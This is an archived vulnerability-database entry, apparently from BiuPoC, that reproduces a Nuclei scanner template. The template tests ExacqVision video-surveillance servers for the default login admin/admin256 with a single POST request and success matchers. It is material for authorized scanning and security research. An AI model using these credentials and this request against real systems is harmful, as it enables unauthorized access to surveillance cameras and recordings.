---
title: 'exacqvision-default-login: ExacqVision Default Login'
cve: ''
severity: 高危
type: ''
vendor: ''
product: ExacqVision
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/exacqvision/exacqvision-default-login.yaml
biupoc_url: https://poc.biu.life/ti/B-eSYY4rB8xRA9jYyVkgeNbvNpZDrZdinqy2C__JVCEesnl0ZIoL1QPMpM5L8SJGJErtyzOmgfWNjiAOsJWIIA
references:
- https://github.com/Elsfa7-110/mynuclei-templates/blob/main/exacqvision-default-login.yaml
- https://github.com/0xmaximus/final_freaking_nuclei_templates/blob/main/exacqvision-default-login.yaml
- https://open-sez.me/default-passwords-exacq.html
- https://www.reddit.com/r/videosurveillance/comments/rvyfzg/reset_exacqvision_admin_password/
- https://ipvm.com/discussions/forgot-exacq-password-what-to-do
- https://cdnpublic.exacq.com/ev-el-quickstart-0509.pdf
- https://exacq.com/downloads/ev-ip-quickstart-0511b.pdf
- https://docs.johnsoncontrols.com/exacq/r/Exacq/en-US/exacqVision-Start-User-Manual/20.03/Getting-started/exacqVision-software-overview/Logging-on-to-a-server
- https://exacq.com/auto/specsheet/uploads/exacqVision%20LC%20Quick%20Start.pdf
- https://cdn.exacq.com/auto/manspec/files_2/exacqvision_user_manuals/web_service/exacqVision_Web_Service_Configuration_User_Manual_(version%208.8).pdf
---

# exacqvision-default-login: ExacqVision Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/B-eSYY4rB8xRA9jYyVkgeNbvNpZDrZdinqy2C__JVCEesnl0ZIoL1QPMpM5L8SJGJErtyzOmgfWNjiAOsJWIIA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：ExacqVision
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

ExacqVision Web Service default login credentials (admin/admin256) were discovered.fofa: ExacqVision

## PoC

```yaml
id: exacqvision-default-login

info:
  name: ExacqVision Default Login
  author: ELSFA7110
  severity: high
  description: ExacqVision Web Service default login credentials (admin/admin256) were discovered.
  reference:
    - https://cdn.exacq.com/auto/manspec/files_2/exacqvision_user_manuals/web_service/exacqVision_Web_Service_Configuration_User_Manual_(version%208.8).pdf
  classification:
    cwe-id: cwe-798
  metadata:
    max-request: 1
  tags: exacqvision,default-login,vuln

http:
  - raw:
      - |
        POST /service.web HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded; charset=UTF-8
        Connection: close

        action=login&u={{username}}&p={{password}}

    payloads:
      username:
        - admin
      password:
        - admin256
    attack: pitchfork

    matchers-condition: and
    matchers:
      - type: status
        status:
          - 200

      - type: word
        part: header
        words:
          - "application/json"

      - type: word
        part: body
        condition: and
        words:
          - '"auth":'
          - '"success": true'
# digest: 4b0a00483046022100cb67fee8b181c34c891ead9adf619f76f219a76c4fc46fa044c380dcd42ef428022100835ade21632696c39f2ccae557559e4bce926c14a6f243bd4db96f1a34b0661c:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_exacqvision-default-login-exacqvision-default-login.yaml`](../../pocs/2025/2025_exacqvision-default-login-exacqvision-default-login.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/exacqvision/exacqvision-default-login.yaml
- https://github.com/Elsfa7-110/mynuclei-templates/blob/main/exacqvision-default-login.yaml
- https://github.com/0xmaximus/final_freaking_nuclei_templates/blob/main/exacqvision-default-login.yaml
- https://open-sez.me/default-passwords-exacq.html
- https://www.reddit.com/r/videosurveillance/comments/rvyfzg/reset_exacqvision_admin_password/
- https://ipvm.com/discussions/forgot-exacq-password-what-to-do
- https://cdnpublic.exacq.com/ev-el-quickstart-0509.pdf
- https://exacq.com/downloads/ev-ip-quickstart-0511b.pdf
- https://docs.johnsoncontrols.com/exacq/r/Exacq/en-US/exacqVision-Start-User-Manual/20.03/Getting-started/exacqVision-software-overview/Logging-on-to-a-server
- https://exacq.com/auto/specsheet/uploads/exacqVision%20LC%20Quick%20Start.pdf
- https://cdn.exacq.com/auto/manspec/files_2/exacqvision_user_manuals/web_service/exacqVision_Web_Service_Configuration_User_Manual_(version%208.8).pdf
